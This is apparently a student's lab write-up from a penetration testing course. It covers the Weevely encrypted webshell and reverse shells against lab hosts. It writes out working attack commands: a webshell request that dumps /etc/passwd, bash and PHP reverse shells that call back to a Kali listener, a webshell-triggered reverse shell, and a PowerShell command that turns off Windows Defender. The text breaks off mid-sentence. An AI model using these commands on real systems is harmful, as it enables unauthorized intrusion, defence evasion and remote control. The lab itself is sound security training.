## Class Activity 8.1 - Weevely

Webshells like simple-backdoor.php are effective but are not terribly stealthy. Basic IDS/IPS systems will be able to detect "shell-like" behavior by seeing content that looks like commands, prompts and sensitive files like /etc/passwd.

### Weevely Documentation

Weevely is an encrypted webshell designed for post-exploitation on web servers. Unlike traditional webshells that transmit commands in plaintext and are easily detected by IDS/IPS, Weevely encrypts all communication between attacker and target, making it much stealthier. It works in three steps: generate a polymorphic PHP agent with weevely generate <password> <agent.php>, upload that agent to the target's web directory, then connect using weevely http://target-ip/path/agent.php <password>. Each generated agent is unique (polymorphic), so signature-based detection fails. Once connected, you can run standard Linux commands like id, whoami, ls, and cat /etc/passwd just like a normal shell, but the traffic is obfuscated. The key advantage is stealth—network captures won't show readable commands or file contents like they do with simple-backdoor.php, making Weevely significantly harder to detect and analyze.

---

Q: Target pippin with a traditional webshell (one without encryption or obfuscation). Capture a dump of /etc/passwd using Wireshark on your interface. Provide a screenshot that shows the relevant tcp stream similar to the one below.  Create a capture filter on port 80 when you do so.

A: First, I opened Wireshark and started running a capture. Next, I ran *curl http://10.0.5.25/upload/webshellv2.php?cmd=cat?/etc/passwd* to get the contents. I added *tcp.port == 80* at the top to filter and then right-clicked the packet > Follow > TCP Stream for the results.

Q: Investigate weevely (a tool in kali). Create a php agent that is uniquely named, upload the agent to pippin and carry on a session similar to the one shown in the screenshot.  Provide a screenshot of your session.

A: I had to update weevely using the [given source](https://medium.com/@hackmyth24/fixing-weevely-on-kali-linux-python-3-13-complete-guide-d3c76ddd476d). I then used *weevely-fixed generate [password] [name].php* to generate an agent then uploaded it to Pippin using the FTP method from the last assignment. Then I ran *weevely-fixed http://10.0.5.25/upload/[name].php [password]. From there, I was connected.

### Assignment Reflections

This assignment was brief and pretty easy. I had to look back at the older lab documentation to remember how to connect to Pippin and upload files. 

## Class Activity 8.2 - Reverse Shells 

A reverse shell occurs when we convince the target to connect to the attacker.  This vastly simplifies command and control because firewall egress rules are nearly always more permissive than ingress rules. Even so, Windows 10 will present us with a problem. In the spirit of living off the land, we will spend some time using target native tools (as opposed to uploading or installing nc on the target) to create a command and control channel between the target and kali.  The "target" is not actually a pen testing target but just a generic Rocky 8.5 Linux server that we can practice on. Some exercises will leverage our previously exploited systems.

### Reverse Shells Documentation

Reverse shells allow compromised targets to initiate outbound connections back to an attacker's listener, bypassing restrictive inbound firewall rules. In this lab, I used netcat listeners (nc -lvnp PORT) on Kali to catch connections from Linux targets using bash (bash -i >& /dev/tcp/IP/PORT 0>&1), Python, and PHP payloads executed through webshells and SSH access.

---

1. Login to sec335-rocky(10.0.17.200) from kali using ssh and your cyber.local credentials.
2. Determine your IP address for your kali vm's eth0
3. On Kali, Create a nc listener on 4449/tcp
4. On Rocky Use a native bash reverse shell to connect back to your listener
5. Interact with sec335-rocky over your kali nc session. 
Q: Run wireshark, create a capture filter on 4449/tcp and capture a command or two entered through the nc session. Provide a screenshot showing the followed tcp stream, similar to the screenshot below.

A: First, I *ssh*ed into 10.0.17.200 using my username seraphim.gerber. Next, I opened a new console and started a Netcat listener using *nc -lvnp 4449*. On the other console, I ran *bash -i >& /dev/tcp/[KALI IP]/4449 0>&1* and waited for it to connect. Then, from the Netcat listener, I was able to run commands. I used the Wireshark filter *tcp.port == 4449*.

Q: Try this out on Pippen by leveraging an uploaded webshell or reverse shell on pippen to run a similar command to connect back to a listener. You may need to upload a small shell script to make this happen, particularly if you are using the simple-backdoor.php script. Provide a screenshot similar to the one below that shows you invoking the reverse shell on the target via curl or your web browser and catching the connection on your kali box.

A: For this one, I started the Netcat listener then on the other console ran *curl 'http://10.0.5.25/upload/webshellv2.php?cmd=bash%20-c%20%22bash%20-i%20%3E%26%20/dev/tcp/10.0.17.101/4449%200%3E%261%22'* to start the session.

Q: Access your windows VM. Provide a screenshot similar to the one below that shows the unsuccessful execution of powershell via cmd.exe followed by the successful reverse shell after you figure out how to turn off Windows Defender.

A: Make sure your Netcat listener is still running. On Windows, I used an Administrator Powershell and ran *Set-MpPreference -DisableRealtimeMonitoring $true* to disable Windows Defender, then the command worked. 

Q: Hit the internet, see if you can create a python2,3 or php reverse shell on any of the linux targets. Provide a screenshot similar to the one below as well as the full text of the command used and the results of the id command invoked on the rocky through the reverse shell.

A: I used https://www.revshells.com/ and got *php -r '$sock=fsockopen("10.0.17.101",4449);exec("sh <&3 >&3 2>&3");'*. I used PHP since Python3 wasn't enabled on Pippin. I also found a URL encoder so I could easily paste it in. This